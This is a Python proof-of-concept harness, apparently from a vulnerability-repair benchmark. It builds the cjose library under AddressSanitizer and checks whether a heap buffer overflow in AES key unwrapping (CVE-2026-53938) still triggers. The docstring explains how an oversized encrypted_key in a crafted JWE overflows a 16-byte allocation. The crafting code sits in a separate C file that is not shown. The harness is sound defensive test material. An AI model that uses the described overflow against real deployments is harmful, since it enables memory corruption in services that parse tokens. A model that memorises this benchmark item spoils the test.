"""PoC for CVE-2026-53938 — cjose AES Key Wrap heap buffer overflow.

_cjose_jwe_decrypt_ek_aes_kw() in src/jwe.c passes an attacker-controlled
encrypted_key length directly to OpenSSL's AES_unwrap_key() without first
validating that it equals (cek_len + 8).  With a 1024-byte oversized key,
AES_unwrap_key() writes 1016 bytes into a 16-byte jwe->cek heap allocation,
causing a heap buffer overflow.

Strategy:
  1. Build cjose static library with -fsanitize=address,undefined (ASAN/UBSAN)
     using autotools (configure + make).
  2. Compile poc_main.c (C driver) linking against libcjose.a + ASAN.
  3. poc_main crafts a tampered compact JWE whose encrypted_key segment is
     1024 bytes (far larger than the expected cek_len + 8 = 24 bytes) and
     calls cjose_jwe_decrypt().
  4. Vulnerable version: ASAN catches the out-of-bounds heap write in
     AES_unwrap_key() and aborts (exit code 1 or signal).
     Fixed version: length check rejects the token before AES_unwrap_key()
     is called; poc_main exits 0.

Outputs JSON conforming to vulnrepair evidence schema 1.0.
"""

import glob
import json
import os
import subprocess
import time

WORKSPACE   = "/workspace"
HARNESS_DIR = "/harness"
POC_MAIN_C  = os.path.join(HARNESS_DIR, "poc_main.c")
POC_MAIN    = os.path.join(WORKSPACE, "poc_main")

STATIC_LIB  = os.path.join(WORKSPACE, "src", ".libs", "libcjose.a")


def emit(outcome, *, elapsed_ms=0.0, detail=""):
    print(
        json.dumps(
            {
                "schema_version": "1.0",
                "harness_ok": True,
                "outcome": outcome,
                "elapsed_ms": round(elapsed_ms, 2),
                "detail": detail,
            }
        )
    )


def run(argv, *, cwd=None, timeout=60, env=None):
    return subprocess.run(
        argv,
        cwd=cwd,
        capture_output=True,
        timeout=timeout,
        env=env if env is not None else os.environ.copy(),
    )


def _strip_crlf(path: str) -> None:
    """Convert CRLF → LF in place (no-op if already LF)."""
    with open(path, "rb") as f:
        data = f.read()
    if b"\r\n" in data:
        with open(path, "wb") as f:
            f.write(data.replace(b"\r\n", b"\n"))


_SHELL_SCRIPTS = {"configure", "missing", "config.sub", "config.guess",
                  "compile", "install-sh", "ltmain.sh", "depcomp"}


def _fix_line_endings(root: str) -> None:
    """Strip CRLF from all known autotools shell scripts under root."""
    import pathlib
    for p in pathlib.Path(root).rglob("*"):
        if not p.is_file():
            continue
        if p.name in _SHELL_SCRIPTS or p.suffix == ".sh":
            try:
                _strip_crlf(str(p))
            except (OSError, PermissionError):
                pass


def build_cjose():
    """autotools configure + make src/ only, with ASAN/UBSAN flags."""
    _fix_line_endings(WORKSPACE)

    makefile = os.path.join(WORKSPACE, "Makefile")
    if not os.path.exists(makefile):
        asan_flags = "-g -O0 -fsanitize=address,undefined -Wno-error"
        r = run(
            [
                "/bin/sh", "./configure",
                f"CFLAGS={asan_flags}",
                f"LDFLAGS=-fsanitize=address,undefined",
            ],
            cwd=WORKSPACE,
            timeout=180,
        )
        if r.returncode != 0:
            return False, "configure failed:\n" + r.stderr.decode(errors="replace")[:800]

    r = run(
        [
            "make", "-C", os.path.join(WORKSPACE, "src"), "-j2",
            "ACLOCAL=true", "AUTOMAKE=true", "AUTOCONF=true", "AUTOHEADER=true",
        ],
        timeout=600,
    )
    if r.returncode != 0:
        return False, "make failed:\n" + r.stderr.decode(errors="replace")[:800]

    return True, ""


def find_static_lib():
    """Return path to libcjose.a built by autotools."""
    candidates = [
        STATIC_LIB,
        os.path.join(WORKSPACE, "src", "libcjose.a"),
    ]
    for pat in [
        os.path.join(WORKSPACE, "**", "libcjose.a"),
    ]:
        candidates += glob.glob(pat, recursive=True)
    for c in candidates:
        if os.path.isfile(c):
            return c
    return None


def compile_poc_main(lib_path):
    """Compile poc_main.c against libcjose.a with ASAN."""
    include_dir = os.path.join(WORKSPACE, "include")
    r = run(
        [
            "gcc",
            "-fsanitize=address,undefined",
            "-o", POC_MAIN,
            POC_MAIN_C,
            f"-I{include_dir}",
            lib_path,
            "-lssl", "-lcrypto", "-ljansson", "-lm",
        ],
        timeout=60,
    )
    if r.returncode != 0:
        return False, "gcc compile failed:\n" + r.stderr.decode(errors="replace")[:600]
    return True, ""


def main():
    t0 = time.perf_counter()

    ok, msg = build_cjose()
    if not ok:
        emit("harness_error", elapsed_ms=(time.perf_counter() - t0) * 1000, detail=msg)
        return

    lib_path = find_static_lib()
    if not lib_path:
        emit("harness_error", elapsed_ms=(time.perf_counter() - t0) * 1000,
             detail="libcjose.a not found after build")
        return

    ok, msg = compile_poc_main(lib_path)
    if not ok:
        emit("harness_error", elapsed_ms=(time.perf_counter() - t0) * 1000, detail=msg)
        return

    # poc_main.c does not free what it allocates; with leak detection on, LeakSanitizer would
    # exit with code 1 even for a correct fix and the PoC would report "vulnerable".
    # Only the heap overflow itself must count, so leak detection is switched off.
    env = {**os.environ, "ASAN_OPTIONS": "halt_on_error=1:exitcode=1:detect_leaks=0"}
    r = run([POC_MAIN], timeout=60, env=env)
    elapsed = (time.perf_counter() - t0) * 1000

    stdout = r.stdout.decode(errors="replace").strip()
    stderr = r.stderr.decode(errors="replace").strip()

    if r.returncode == 0:
        emit("clean", elapsed_ms=elapsed,
             detail="poc_main exited 0 — length check rejected oversized key gracefully")
    elif r.returncode == 2:
        emit("harness_error", elapsed_ms=elapsed,
             detail=f"poc_main setup error (rc=2): {(stdout or stderr)[:300]}")
    else:
        sig_info = (f" (signal {-r.returncode})" if r.returncode < 0
                    else f" (exit {r.returncode})")
        emit("vulnerable", elapsed_ms=elapsed,
             detail=f"poc_main aborted by ASAN/signal{sig_info} — "
                    f"heap overflow in AES_unwrap_key: {stderr[:200]}")


if __name__ == "__main__":
    main()
